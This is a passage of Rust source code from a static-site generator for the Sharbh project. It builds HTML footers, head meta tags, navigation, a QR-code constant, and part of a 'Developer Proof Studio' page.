<li><a href=\"{footer_showcase}\">Morph Showcase</a></li>\
<li><a href=\"{footer_learn}\">Learn &amp; Drills</a></li>\
<li><a href=\"{footer_roadmap}\">Release Roadmap</a></li>\
{footer_benchmarks_li}\
<li><a href=\"{footer_brand}\">Brand &amp; Tokens</a></li>\
<li><a href=\"{footer_downloads}\">Downloads</a></li>\
</ul></div>\
<div class=\"footer-col\"><h2>Tantrh</h2><ul>\
<li><a href=\"https://tantrh.com/\" rel=\"noopener noreferrer\" target=\"_blank\">Built by Tantrh</a></li>\
<li><a href=\"https://tantrh.com/security/\" rel=\"noopener noreferrer\" target=\"_blank\">Security &amp; Trust</a></li>\
{footer_labs_li}\
{footer_investors_li}\
<li><a href=\"https://hub.sharbh.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Sharbh Hub</a></li>\
<li><a href=\"https://market.sharbh.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Sharbh Marketplace</a></li>\
<li><a href=\"https://prangri.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Prangri</a></li>\
<li><a href=\"https://shulni.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Shulni</a></li>\
<li><a href=\"https://mandrh.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Mandrh (OS)</a></li>\
<li><a href=\"https://github.com/Tantrh/sharbh\" rel=\"noopener noreferrer\" target=\"_blank\">GitHub Source</a></li>\
<li><a href=\"{}\">llms.txt</a></li>\
<li><a href=\"{}\">RSS Changelog</a></li>\
<li><a href=\"{}\">build-manifest.json</a></li>\
</ul></div>\
</div>\
<div class=\"footer-bottom\"><div class=\"footer-inner\">\
<span><strong>SHARBH</strong> &middot; Apache-2.0 License &middot; NOTICE &middot; ASD-STE100 Issue 9</span>\
<span class=\"nowrap\">{footer_mode_note} &middot; Commit <code>{}</code></span>\
</div></div></footer>\n",
            html_escape(&resolver.href("/")),
            html_escape(&resolver.href("/docs/")),
            html_escape(&resolver.href(&format!("{}/", p.specs))),
            html_escape(&resolver.href(&format!("{}/", p.adr))),
            html_escape(&resolver.href(&format!("{}/", p.features))),
            html_escape(&resolver.href(&format!("{}/", p.research))),
            html_escape(&resolver.href(&format!("{}/agents/", p.guides))),
            html_escape(&resolver.href("/llms.txt")),
            html_escape(&resolver.href("/rss.xml")),
            html_escape(&resolver.href("/build-manifest.json")),
            html_escape(&short_sha),
        )
    };

    let mobile_nav = format!(
        "<nav id=\"mobile-nav\" class=\"mobile-nav\" popover=\"auto\" aria-label=\"Mobile\">\
<div class=\"pop-head\"><strong>Navigation</strong><button type=\"button\" class=\"pop-close\" popovertarget=\"mobile-nav\" popovertargetaction=\"hide\">Esc<span class=\"sr-only\"> close</span></button></div>\
<div class=\"mobile-nav-list\">{mobile_links}</div>\
<div class=\"mobile-ctl-group\">{}</div></nav>\n",
        nx::render_mobile_appearance_controls()
    );

    let theme_meta = theme_color_meta(data);
    let (og_w, og_h) = if meta.og_image.is_some() {
        ("1200", "630")
    } else {
        ("1280", "640")
    };
    let og_image_url = html_escape(&format!(
        "{}{}",
        resolver.origin,
        resolver.asset(meta.og_image.unwrap_or("brand/social-preview.png"))
    ));
    let og_title_val = html_escape(meta.og_title.unwrap_or(&page_title));
    let og_desc_val = html_escape(meta.og_description.unwrap_or(description));
    let og_alt = html_escape(meta.og_title.unwrap_or(&page_title));
    let rss_href = html_escape(&resolver.href("/rss.xml"));
    let extra_head = meta.extra_head.unwrap_or("");
    format!(
        "<!doctype html>\n\
<html lang=\"en\">\n\
<head>\n\
<meta charset=\"utf-8\">\n\
<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">\n\
{theme_meta}{csp_meta}<title>{}</title>\n\
<meta name=\"description\" content=\"{}\">\n\
<link rel=\"canonical\" href=\"{}\">\n\
<meta property=\"og:site_name\" content=\"Sharbh\">\n\
<meta property=\"og:locale\" content=\"en_US\">\n\
<meta property=\"og:title\" content=\"{og_title_val}\">\n\
<meta property=\"og:description\" content=\"{og_desc_val}\">\n\
<meta property=\"og:url\" content=\"{}\">\n\
<meta property=\"og:type\" content=\"website\">\n\
<meta property=\"og:image\" content=\"{og_image_url}\">\n\
<meta property=\"og:image:width\" content=\"{og_w}\">\n\
<meta property=\"og:image:height\" content=\"{og_h}\">\n\
<meta property=\"og:image:alt\" content=\"{og_alt}\">\n\
<meta name=\"twitter:card\" content=\"summary_large_image\">\n\
<meta name=\"twitter:title\" content=\"{og_title_val}\">\n\
<meta name=\"twitter:description\" content=\"{og_desc_val}\">\n\
<meta name=\"twitter:image\" content=\"{og_image_url}\">\n\
<link rel=\"alternate\" type=\"application/rss+xml\" title=\"Sharbh Changelog\" href=\"{rss_href}\">\n\
<link rel=\"icon\" href=\"{}\" sizes=\"32x32\">\n\
<link rel=\"icon\" type=\"image/png\" sizes=\"32x32\" href=\"{}\">\n\
<link rel=\"apple-touch-icon\" sizes=\"180x180\" href=\"{}\">\n\
<link rel=\"stylesheet\" href=\"{}\">\n\
<link rel=\"stylesheet\" href=\"{}\">\n\
{studio_css_link}{arcade_css_link}{flagship_css_link}{extra_head}</head>\n\
<body class=\"{body_cls}\">\n\
{}\
<a class=\"skip-link\" href=\"#content\">Skip to content</a>\n\
<header class=\"site-header\"><div class=\"header-inner\">\n\
<div class=\"brand-cluster\"><a class=\"brand-parent\" href=\"https://tantrh.com/\" rel=\"noopener noreferrer\" target=\"_blank\">TANTRH</a><span class=\"brand-sep\" aria-hidden=\"true\">/</span><a class=\"brand-link\" href=\"{}\"><img class=\"brand-mark svg-dark\" src=\"{}\" alt=\"\" width=\"24\" height=\"24\"><img class=\"brand-mark svg-light\" src=\"{}\" alt=\"\" width=\"24\" height=\"24\"><span>Sharbh</span></a></div>\n\
<nav class=\"nav-primary\" aria-label=\"Primary\">{nav_links}</nav>\n\
<div class=\"nav-actions\">\n\
{}\n\
<button type=\"button\" class=\"mobile-menu-btn\" popovertarget=\"mobile-nav\" title=\"Menu\" aria-label=\"Open menu\"><svg class=\"icon\" width=\"16\" height=\"16\" viewBox=\"0 0 24 24\" fill=\"none\" stroke=\"currentColor\" stroke-width=\"1.75\" stroke-linecap=\"round\" stroke-linejoin=\"round\" aria-hidden=\"true\"><path d=\"M4 7h16M4 12h16M4 17h16\"/></svg><span class=\"sr-only\">Menu</span></button>\n\
</div></div></header>\n\
{}\
{mobile_nav}\
<main id=\"content\"><div class=\"container\">\n\
{body_html}\n\
</div></main>\n\
{footer_html}\
{arcade_script_tag}{flagship_script_tag}{island_script_tag}</body>\n\
</html>\n",
        html_escape(&page_title),
        html_escape(description),
        html_escape(&canonical),
        html_escape(&canonical),
        html_escape(&resolver.href("/favicon.ico")),
        html_escape(&resolver.asset("favicon-32x32.png")),
        html_escape(&resolver.asset("apple-touch-icon.png")),
        html_escape(&resolver.asset("site.css")),
        html_escape(&resolver.asset("nx.css")),
        nx::render_editorial_state_inputs(),
        html_escape(&resolver.href("/")),
        html_escape(&resolver.asset("print/mark-dark.svg")),
        html_escape(&resolver.asset("print/mark-light.svg")),
        nx::render_editorial_header_controls(
            "https://github.com/Tantrh/sharbh",
            "GitHub Repository (opens in a new tab)",
        ),
        nx::render_appearance_popover(),
    )
}

const DEFAULT_OPTICAL_FRAME: &str = "SRX-FRONTIER-V1:1/1:O/E4LE EDM-DXW7:86K4F-KEWQE1ECV CPEDI34 24OQEGEC$JC7X5*ED53D78EO4FZ$5TD4ZKES9EY2CX C0VC 3E0VC+8DH8FXW7QF4UJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCUJCCIC4E1YKE1WE .C-3EBWE5$CS2CPVD/PDBM6+8DH8FXW7SF44VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VC4VCTTC4E1ZKEIEC  C23C5/DZ9FLQEYPCI346341:6QW6646646D36";
const DEFAULT_OPTICAL_SHA256: &str =
    "fd33cdd6d502a64e4218c30eec31818df3dabf79a0764ff3e48256de9ead8d9e";
const DEFAULT_OPTICAL_QR_PATH: &str = "M4 4h7v1h-7zM12 4h1v1h-1zM16 4h1v1h-1zM21 4h1v1h-1zM25 4h1v1h-1zM27 4h3v1h-3zM31 4h1v1h-1zM33 4h6v1h-6zM42 4h5v1h-5zM48 4h4v1h-4zM54 4h7v1h-7zM4 5h1v1h-1zM10 5h1v1h-1zM14 5h1v1h-1zM20 5h1v1h-1zM22 5h1v1h-1zM24 5h1v1h-1zM26 5h1v1h-1zM28 5h1v1h-1zM30 5h2v1h-2zM33 5h2v1h-2zM36 5h1v1h-1zM38 5h1v1h-1zM40 5h1v1h-1zM42 5h1v1h-1zM45 5h2v1h-2zM48 5h1v1h-1zM51 5h1v1h-1zM54 5h1v1h-1zM60 5h1v1h-1zM4 6h1v1h-1zM6 6h3v1h-3zM10 6h1v1h-1zM12 6h2v1h-2zM15 6h1v1h-1zM18 6h1v1h-1zM20 6h1v1h-1zM24 6h1v1h-1zM27 6h1v1h-1zM31 6h2v1h-2zM34 6h2v1h-2zM38 6h1v1h-1zM40 6h3v1h-3zM45 6h1v1h-1zM49 6h3v1h-3zM54 6h1v1h-1zM56 6h3v1h-3zM60 6h1v1h-1zM4 7h1v1h-1zM6 7h3v1h-3zM10 7h1v1h-1zM12 7h1v1h-1zM28 7h2v1h-2zM32 7h1v1h-1zM35 7h1v1h-1zM37 7h3v1h-3zM41 7h2v1h-2zM44 7h2v1h-2zM49 7h1v1h-1zM51 7h1v1h-1zM54 7h1v1h-1zM56 7h3v1h-3zM60 7h1v1h-1zM4 8h1v1h-1zM6 8h3v1h-3zM10 8h1v1h-1zM12 8h4v1h-4zM17 8h1v1h-1zM21 8h1v1h-1zM23 8h1v1h-1zM26 8h10v1h-10zM39 8h3v1h-3zM44 8h4v1h-4zM49 8h1v1h-1zM51 8h1v1h-1zM54 8h1v1h-1zM56 8h3v1h-3zM60 8h1v1h-1zM4 9h1v1h-1zM10 9h1v1h-1zM17 9h1v1h-1zM19 9h2v1h-2zM22 9h3v1h-3zM26 9h2v1h-2zM29 9h2v1h-2zM34 9h3v1h-3zM38 9h3v1h-3zM42 9h6v1h-6zM50 9h1v1h-1zM54 9h1v1h-1zM60 9h1v1h-1zM4 10h7v1h-7zM12 10h1v1h-1zM14 10h1v1h-1zM16 10h1v1h-1zM18 10h1v1h-1zM20 10h1v1h-1zM22 10h1v1h-1zM24 10h1v1h-1zM26 10h1v1h-1zM28 10h1v1h-1zM30 10h1v1h-1zM32 10h1v1h-1zM34 10h1v1h-1zM36 10h1v1h-1zM38 10h1v1h-1zM40 10h1v1h-1zM42 10h1v1h-1zM44 10h1v1h-1zM46 10h1v1h-1zM48 10h1v1h-1zM50 10h1v1h-1zM52 10h1v1h-1zM54 10h7v1h-7zM13 11h4v1h-4zM22 11h2v1h-2zM25 11h2v1h-2zM28 11h1v1h-1zM30 11h1v1h-1zM34 11h1v1h-1zM36 11h4v1h-4zM45 11h1v1h-1zM47 11h3v1h-3zM4 12h4v1h-4zM10 12h1v1h-1zM12 12h1v1h-1zM16 12h2v1h-2zM21 12h6v1h-6zM28 12h1v1h-1zM30 12h5v1h-5zM38 12h1v1h-1zM40 12h2v1h-2zM43 12h2v1h-2zM46 12h1v1h-1zM48 12h1v1h-1zM51 12h3v1h-3zM56 12h3v1h-3zM60 12h1v1h-1zM4 13h2v1h-2zM9 13h1v1h-1zM11 13h2v1h-2zM15 13h1v1h-1zM19 13h3v1h-3zM25 13h1v1h-1zM27 13h1v1h-1zM30 13h1v1h-1zM33 13h2v1h-2zM37 13h1v1h-1zM39 13h2v1h-2zM43 13h1v1h-1zM45 13h2v1h-2zM49 13h2v1h-2zM54 13h2v1h-2zM57 13h1v1h-1zM5 14h4v1h-4zM10 14h3v1h-3zM14 14h1v1h-1zM17 14h1v1h-1zM19 14h1v1h-1zM21 14h1v1h-1zM24 14h1v1h-1zM26 14h1v1h-1zM28 14h3v1h-3zM33 14h2v1h-2zM37 14h1v1h-1zM39 14h4v1h-4zM44 14h1v1h-1zM47 14h1v1h-1zM49 14h1v1h-1zM51 14h4v1h-4zM57 14h2v1h-2zM60 14h1v1h-1zM9 15h1v1h-1zM13 15h1v1h-1zM16 15h3v1h-3zM21 15h1v1h-1zM23 15h2v1h-2zM26 15h3v1h-3zM31 15h3v1h-3zM40 15h1v1h-1zM48 15h1v1h-1zM50 15h1v1h-1zM52 15h1v1h-1zM54 15h5v1h-5zM6 16h1v1h-1zM8 16h3v1h-3zM15 16h1v1h-1zM17 16h2v1h-2zM20 16h1v1h-1zM22 16h2v1h-2zM26 16h2v1h-2zM31 16h1v1h-1zM33 16h2v1h-2zM37 16h2v1h-2zM41 16h3v1h-3zM47 16h3v1h-3zM53 16h1v1h-1zM56 16h2v1h-2zM4 17h1v1h-1zM6 17h4v1h-4zM11 17h1v1h-1zM15 17h2v1h-2zM18 17h1v1h-1zM20 17h1v1h-1zM23 17h3v1h-3zM27 17h1v1h-1zM29 17h2v1h-2zM32 17h4v1h-4zM42 17h1v1h-1zM53 17h1v1h-1zM56 17h2v1h-2zM6 18h1v1h-1zM10 18h2v1h-2zM13 18h6v1h-6zM21 18h3v1h-3zM28 18h1v1h-1zM33 18h1v1h-1zM36 18h1v1h-1zM38 18h1v1h-1zM40 18h1v1h-1zM45 18h1v1h-1zM48 18h1v1h-1zM51 18h1v1h-1zM53 18h1v1h-1zM57 18h3v1h-3zM4 19h1v1h-1zM7 19h1v1h-1zM9 19h1v1h-1zM11 19h1v1h-1zM13 19h1v1h-1zM15 19h2v1h-2zM18 19h1v1h-1zM22 19h2v1h-2zM25 19h2v1h-2zM30 19h6v1h-6zM38 19h1v1h-1zM40 19h3v1h-3zM44 19h2v1h-2zM47 19h1v1h-1zM49 19h1v1h-1zM52 19h3v1h-3zM56 19h2v1h-2zM59 19h1v1h-1zM6 20h2v1h-2zM10 20h3v1h-3zM14 20h1v1h-1zM17 20h1v1h-1zM19 20h1v1h-1zM21 20h2v1h-2zM24 20h2v1h-2zM28 20h3v1h-3zM32 20h4v1h-4zM39 20h2v1h-2zM44 20h2v1h-2zM47 20h1v1h-1zM51 20h1v1h-1zM53 20h1v1h-1zM56 20h1v1h-1zM60 20h1v1h-1zM11 21h1v1h-1zM14 21h1v1h-1zM16 21h1v1h-1zM18 21h4v1h-4zM23 21h1v1h-1zM26 21h1v1h-1zM28 21h2v1h-2zM32 21h3v1h-3zM39 21h1v1h-1zM41 21h2v1h-2zM45 21h1v1h-1zM47 21h1v1h-1zM49 21h6v1h-6zM58 21h3v1h-3zM5 22h2v1h-2zM10 22h1v1h-1zM20 22h1v1h-1zM23 22h2v1h-2zM26 22h1v1h-1zM28 22h2v1h-2zM31 22h1v1h-1zM34 22h1v1h-1zM37 22h3v1h-3zM41 22h1v1h-1zM43 22h3v1h-3zM48 22h1v1h-1zM51 22h1v1h-1zM55 22h1v1h-1zM4 23h1v1h-1zM6 23h2v1h-2zM11 23h8v1h-8zM20 23h2v1h-2zM23 23h2v1h-2zM29 23h5v1h-5zM36 23h1v1h-1zM38 23h2v1h-2zM43 23h1v1h-1zM47 23h1v1h-1zM50 23h1v1h-1zM52 23h4v1h-4zM57 23h2v1h-2zM5 24h2v1h-2zM8 24h1v1h-1zM10 24h2v1h-2zM17 24h1v1h-1zM20 24h1v1h-1zM25 24h2v1h-2zM32 24h3v1h-3zM36 24h1v1h-1zM39 24h1v1h-1zM41 24h1v1h-1zM48 24h1v1h-1zM50 24h1v1h-1zM53 24h1v1h-1zM60 24h1v1h-1zM4 25h1v1h-1zM9 25h1v1h-1zM13 25h1v1h-1zM15 25h1v1h-1zM17 25h1v1h-1zM20 25h3v1h-3zM26 25h1v1h-1zM36 25h1v1h-1zM38 25h1v1h-1zM41 25h2v1h-2zM44 25h1v1h-1zM47 25h2v1h-2zM50 25h1v1h-1zM54 25h1v1h-1zM57 25h3v1h-3zM4 26h2v1h-2zM7 26h1v1h-1zM10 26h1v1h-1zM15 26h1v1h-1zM17 26h2v1h-2zM20 26h8v1h-8zM29 26h14v1h-14zM45 26h3v1h-3zM49 26h4v1h-4zM54 26h3v1h-3zM60 26h1v1h-1zM4 27h1v1h-1zM7 27h1v1h-1zM9 27h1v1h-1zM12 27h3v1h-3zM16 27h4v1h-4zM23 27h1v1h-1zM25 27h2v1h-2zM28 27h2v1h-2zM31 27h1v1h-1zM34 27h1v1h-1zM36 27h8v1h-8zM52 27h1v1h-1zM56 27h2v1h-2zM59 27h1v1h-1zM4 28h1v1h-1zM10 28h1v1h-1zM13 28h1v1h-1zM17 28h5v1h-5zM25 28h1v1h-1zM29 28h1v1h-1zM31 28h2v1h-2zM34 28h1v1h-1zM36 28h1v1h-1zM40 28h2v1h-2zM43 28h1v1h-1zM45 28h2v1h-2zM49 28h3v1h-3zM53 28h1v1h-1zM55 28h1v1h-1zM57 28h1v1h-1zM59 28h1v1h-1zM4 29h1v1h-1zM8 29h2v1h-2zM11 29h1v1h-1zM14 29h2v1h-2zM17 29h3v1h-3zM25 29h1v1h-1zM27 29h2v1h-2zM30 29h2v1h-2zM33 29h2v1h-2zM36 29h3v1h-3zM40 29h1v1h-1zM43 29h6v1h-6zM51 29h2v1h-2zM54 29h1v1h-1zM56 29h5v1h-5zM4 30h1v1h-1zM7 30h6v1h-6zM15 30h2v1h-2zM20 30h5v1h-5zM26 30h1v1h-1zM29 30h8v1h-8zM38 30h4v1h-4zM44 30h1v1h-1zM48 30h1v1h-1zM52 30h7v1h-7zM60 30h1v1h-1zM4 31h2v1h-2zM8 31h1v1h-1zM12 31h5v1h-5zM20 31h1v1h-1zM23 31h1v1h-1zM25 31h1v1h-1zM28 31h3v1h-3zM34 31h5v1h-5zM43 31h1v1h-1zM45 31h1v1h-1zM48 31h1v1h-1zM50 31h1v1h-1zM52 31h1v1h-1zM56 31h1v1h-1zM58 31h1v1h-1zM7 32h2v1h-2zM10 32h1v1h-1zM12 32h2v1h-2zM16 32h5v1h-5zM22 32h2v1h-2zM27 32h1v1h-1zM30 32h1v1h-1zM32 32h1v1h-1zM34 32h3v1h-3zM38 32h1v1h-1zM42 32h1v1h-1zM44 32h1v1h-1zM46 32h1v1h-1zM48 32h1v1h-1zM51 32h2v1h-2zM54 32h1v1h-1zM56 32h5v1h-5zM5 33h1v1h-1zM7 33h2v1h-2zM12 33h1v1h-1zM15 33h3v1h-3zM19 33h1v1h-1zM23 33h1v1h-1zM26 33h3v1h-3zM30 33h1v1h-1zM34 33h1v1h-1zM37 33h1v1h-1zM41 33h2v1h-2zM45 33h5v1h-5zM52 33h1v1h-1zM56 33h3v1h-3zM4 34h1v1h-1zM8 34h6v1h-6zM15 34h6v1h-6zM24 34h1v1h-1zM26 34h1v1h-1zM29 34h7v1h-7zM37 34h1v1h-1zM39 34h1v1h-1zM41 34h2v1h-2zM48 34h2v1h-2zM52 34h5v1h-5zM58 34h2v1h-2zM9 35h1v1h-1zM11 35h3v1h-3zM15 35h2v1h-2zM19 35h3v1h-3zM23 35h2v1h-2zM26 35h3v1h-3zM30 35h1v1h-1zM32 35h2v1h-2zM35 35h2v1h-2zM39 35h1v1h-1zM43 35h2v1h-2zM48 35h2v1h-2zM54 35h1v1h-1zM58 35h1v1h-1zM60 35h1v1h-1zM5 36h4v1h-4zM10 36h1v1h-1zM13 36h3v1h-3zM17 36h1v1h-1zM19 36h1v1h-1zM23 36h1v1h-1zM26 36h5v1h-5zM32 36h1v1h-1zM37 36h1v1h-1zM39 36h1v1h-1zM42 36h1v1h-1zM44 36h2v1h-2zM47 36h1v1h-1zM49 36h2v1h-2zM52 36h3v1h-3zM56 36h1v1h-1zM6 37h2v1h-2zM9 37h1v1h-1zM11 37h1v1h-1zM19 37h1v1h-1zM21 37h1v1h-1zM23 37h1v1h-1zM27 37h2v1h-2zM33 37h2v1h-2zM36 37h4v1h-4zM43 37h5v1h-5zM49 37h4v1h-4zM58 37h3v1h-3zM4 38h2v1h-2zM7 38h2v1h-2zM10 38h1v1h-1zM13 38h1v1h-1zM15 38h1v1h-1zM20 38h2v1h-2zM23 38h3v1h-3zM28 38h2v1h-2zM32 38h2v1h-2zM35 38h2v1h-2zM38 38h1v1h-1zM41 38h3v1h-3zM45 38h4v1h-4zM52 38h2v1h-2zM55 38h2v1h-2zM58 38h2v1h-2zM8 39h2v1h-2zM17 39h1v1h-1zM19 39h1v1h-1zM21 39h2v1h-2zM24 39h4v1h-4zM30 39h1v1h-1zM33 39h1v1h-1zM35 39h1v1h-1zM37 39h1v1h-1zM39 39h3v1h-3zM43 39h1v1h-1zM46 39h3v1h-3zM52 39h1v1h-1zM55 39h1v1h-1zM57 39h4v1h-4zM4 40h3v1h-3zM8 40h5v1h-5zM14 40h1v1h-1zM16 40h1v1h-1zM18 40h1v1h-1zM28 40h3v1h-3zM32 40h1v1h-1zM34 40h1v1h-1zM37 40h2v1h-2zM41 40h5v1h-5zM47 40h2v1h-2zM53 40h3v1h-3zM57 40h4v1h-4zM4 41h2v1h-2zM9 41h1v1h-1zM12 41h1v1h-1zM17 41h2v1h-2zM22 41h2v1h-2zM26 41h1v1h-1zM29 41h1v1h-1zM31 41h3v1h-3zM35 41h2v1h-2zM41 41h2v1h-2zM45 41h2v1h-2zM48 41h1v1h-1zM51 41h1v1h-1zM53 41h2v1h-2zM56 41h1v1h-1zM58 41h3v1h-3zM5 42h2v1h-2zM8 42h1v1h-1zM10 42h1v1h-1zM13 42h1v1h-1zM17 42h4v1h-4zM23 42h2v1h-2zM26 42h1v1h-1zM29 42h3v1h-3zM33 42h1v1h-1zM37 42h1v1h-1zM39 42h1v1h-1zM41 42h1v1h-1zM43 42h2v1h-2zM46 42h1v1h-1zM49 42h1v1h-1zM52 42h2v1h-2zM56 42h3v1h-3zM60 42h1v1h-1zM7 43h1v1h-1zM9 43h1v1h-1zM11 43h2v1h-2zM14 43h3v1h-3zM19 43h1v1h-1zM21 43h1v1h-1zM23 43h3v1h-3zM27 43h2v1h-2zM31 43h4v1h-4zM36 43h1v1h-1zM39 43h2v1h-2zM45 43h2v1h-2zM49 43h1v1h-1zM51 43h1v1h-1zM53 43h4v1h-4zM58 43h1v1h-1zM60 43h1v1h-1zM6 44h1v1h-1zM9 44h7v1h-7zM17 44h1v1h-1zM19 44h2v1h-2zM25 44h1v1h-1zM27 44h2v1h-2zM33 44h4v1h-4zM39 44h1v1h-1zM42 44h1v1h-1zM44 44h2v1h-2zM47 44h2v1h-2zM51 44h1v1h-1zM53 44h1v1h-1zM59 44h1v1h-1zM4 45h1v1h-1zM7 45h1v1h-1zM9 45h1v1h-1zM11 45h1v1h-1zM13 45h1v1h-1zM15 45h1v1h-1zM17 45h3v1h-3zM23 45h4v1h-4zM29 45h1v1h-1zM33 45h4v1h-4zM40 45h2v1h-2zM44 45h1v1h-1zM48 45h1v1h-1zM54 45h1v1h-1zM58 45h1v1h-1zM60 45h1v1h-1zM4 46h2v1h-2zM7 46h2v1h-2zM10 46h1v1h-1zM14 46h1v1h-1zM16 46h1v1h-1zM22 46h2v1h-2zM26 46h1v1h-1zM32 46h1v1h-1zM34 46h1v1h-1zM37 46h2v1h-2zM40 46h1v1h-1zM42 46h1v1h-1zM44 46h3v1h-3zM49 46h2v1h-2zM53 46h1v1h-1zM55 46h3v1h-3zM9 47h1v1h-1zM14 47h1v1h-1zM16 47h4v1h-4zM24 47h1v1h-1zM26 47h4v1h-4zM31 47h4v1h-4zM36 47h1v1h-1zM38 47h1v1h-1zM40 47h1v1h-1zM42 47h1v1h-1zM44 47h6v1h-6zM51 47h1v1h-1zM53 47h4v1h-4zM58 47h1v1h-1zM4 48h1v1h-1zM6 48h2v1h-2zM9 48h2v1h-2zM13 48h1v1h-1zM15 48h1v1h-1zM17 48h1v1h-1zM20 48h1v1h-1zM24 48h2v1h-2zM28 48h2v1h-2zM35 48h1v1h-1zM37 48h1v1h-1zM39 48h2v1h-2zM42 48h1v1h-1zM52 48h2v1h-2zM55 48h2v1h-2zM58 48h1v1h-1zM60 48h1v1h-1zM4 49h6v1h-6zM13 49h3v1h-3zM21 49h2v1h-2zM25 49h1v1h-1zM27 49h1v1h-1zM30 49h1v1h-1zM32 49h1v1h-1zM35 49h1v1h-1zM37 49h4v1h-4zM45 49h2v1h-2zM48 49h2v1h-2zM52 49h3v1h-3zM56 49h1v1h-1zM58 49h1v1h-1zM60 49h1v1h-1zM4 50h1v1h-1zM6 50h1v1h-1zM9 50h3v1h-3zM14 50h3v1h-3zM20 50h1v1h-1zM22 50h3v1h-3zM27 50h1v1h-1zM33 50h2v1h-2zM36 50h1v1h-1zM38 50h1v1h-1zM41 50h2v1h-2zM48 50h3v1h-3zM53 50h1v1h-1zM55 50h3v1h-3zM60 50h1v1h-1zM4 51h5v1h-5zM12 51h1v1h-1zM14 51h2v1h-2zM19 51h1v1h-1zM21 51h2v1h-2zM24 51h1v1h-1zM28 51h2v1h-2zM33 51h2v1h-2zM37 51h2v1h-2zM42 51h2v1h-2zM45 51h1v1h-1zM47 51h2v1h-2zM53 51h4v1h-4zM60 51h1v1h-1zM10 52h3v1h-3zM15 52h1v1h-1zM17 52h4v1h-4zM25 52h2v1h-2zM28 52h8v1h-8zM37 52h5v1h-5zM43 52h1v1h-1zM45 52h4v1h-4zM52 52h5v1h-5zM58 52h3v1h-3zM12 53h1v1h-1zM17 53h3v1h-3zM24 53h1v1h-1zM30 53h1v1h-1zM34 53h2v1h-2zM37 53h2v1h-2zM41 53h3v1h-3zM45 53h1v1h-1zM47 53h3v1h-3zM51 53h2v1h-2zM56 53h2v1h-2zM60 53h1v1h-1zM4 54h7v1h-7zM16 54h3v1h-3zM21 54h2v1h-2zM25 54h2v1h-2zM29 54h2v1h-2zM32 54h1v1h-1zM34 54h1v1h-1zM38 54h1v1h-1zM40 54h1v1h-1zM43 54h1v1h-1zM45 54h1v1h-1zM47 54h2v1h-2zM52 54h1v1h-1zM54 54h1v1h-1zM56 54h5v1h-5zM4 55h1v1h-1zM10 55h1v1h-1zM13 55h1v1h-1zM19 55h1v1h-1zM23 55h1v1h-1zM27 55h4v1h-4zM34 55h2v1h-2zM39 55h3v1h-3zM44 55h1v1h-1zM47 55h6v1h-6zM56 55h2v1h-2zM60 55h1v1h-1zM4 56h1v1h-1zM6 56h3v1h-3zM10 56h1v1h-1zM13 56h2v1h-2zM17 56h1v1h-1zM21 56h1v1h-1zM23 56h2v1h-2zM27 56h1v1h-1zM29 56h8v1h-8zM39 56h2v1h-2zM42 56h1v1h-1zM44 56h4v1h-4zM51 56h6v1h-6zM59 56h2v1h-2zM4 57h1v1h-1zM6 57h3v1h-3zM10 57h1v1h-1zM12 57h1v1h-1zM14 57h1v1h-1zM16 57h4v1h-4zM23 57h1v1h-1zM25 57h3v1h-3zM32 57h1v1h-1zM36 57h2v1h-2zM41 57h1v1h-1zM43 57h1v1h-1zM45 57h1v1h-1zM47 57h1v1h-1zM55 57h2v1h-2zM58 57h3v1h-3zM4 58h1v1h-1zM6 58h3v1h-3zM10 58h1v1h-1zM12 58h1v1h-1zM15 58h2v1h-2zM19 58h5v1h-5zM27 58h1v1h-1zM29 58h1v1h-1zM31 58h4v1h-4zM39 58h1v1h-1zM41 58h1v1h-1zM45 58h1v1h-1zM47 58h1v1h-1zM49 58h1v1h-1zM51 58h2v1h-2zM54 58h3v1h-3zM4 59h1v1h-1zM10 59h1v1h-1zM12 59h1v1h-1zM16 59h2v1h-2zM19 59h3v1h-3zM24 59h3v1h-3zM32 59h1v1h-1zM36 59h1v1h-1zM39 59h3v1h-3zM43 59h1v1h-1zM49 59h3v1h-3zM53 59h1v1h-1zM4 60h7v1h-7zM12 60h3v1h-3zM17 60h1v1h-1zM19 60h2v1h-2zM24 60h2v1h-2zM27 60h1v1h-1zM29 60h3v1h-3zM34 60h1v1h-1zM36 60h1v1h-1zM38 60h1v1h-1zM40 60h3v1h-3zM44 60h1v1h-1zM48 60h2v1h-2zM51 60h1v1h-1zM53 60h1v1h-1zM58 60h2v1h-2z";

fn render_policy_studio_page(data: &SiteData, resolver: &UrlResolver) -> String {
    let traces = &data.grammar_traces;
    let mut grammar_cases_html = String::new();
    for (idx, case) in traces.cases.iter().enumerate() {
        let open_attr = if idx == 0 { " open" } else { "" };
        grammar_cases_html.push_str(&format!(
            "<details class=\"nx-acc-item\" name=\"grammar-trace\"{open_attr}><summary class=\"nx-acc-sum\"><span>{}</span><span class=\"nx-acc-icon\" aria-hidden=\"true\">+</span></summary><div class=\"nx-acc-body\"><p>{}</p><pre class=\"nx-step-code\"><code>{}  -&gt; {} ({}/{} B accepted)</code></pre></div></details>\n",
            html_escape(&case.title),
            html_escape(&case.summary),
            html_escape(&case.input),
            html_escape(&case.verdict_label),
            case.expected_accepted_bytes,
            case.input.len(),
        ));
    }
    let live_badge = if resolver.island_assets.is_some() {
        "<span class=\"nx-badge nx-badge--ok\">Live Rust-WASM</span>"
    } else {
        "<span class=\"nx-badge nx-badge--info\">Static Fallback</span>"
    };
    let status_text = if resolver.island_assets.is_some() {
        "Ready · loading SRI-pinned Rust-WASM policy engine · 0 Hz idle"
    } else {
        "Static fallback active (build with --island-dir to activate live Rust-WASM)"
    };
    format!(
        "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Learn</a> / Developer Proof Studio</p>\n\
<div class=\"eyebrow\">{} OFFLINE TRUST BOUNDARIES &middot; 4-TAB DEVELOPER PROOF STUDIO</div>\n\
<h1>Sharbh Developer Proof Studio</h1>\n\
<p class=\"lead\">Inspect four offline trust boundaries for local AI agents in one place: tighten-only org policy locks, air-gap Base45 QR transfer frames, build-verified JSON grammar token masks, and Sensitive Vaults with purge tombstone previews.</p>\n\
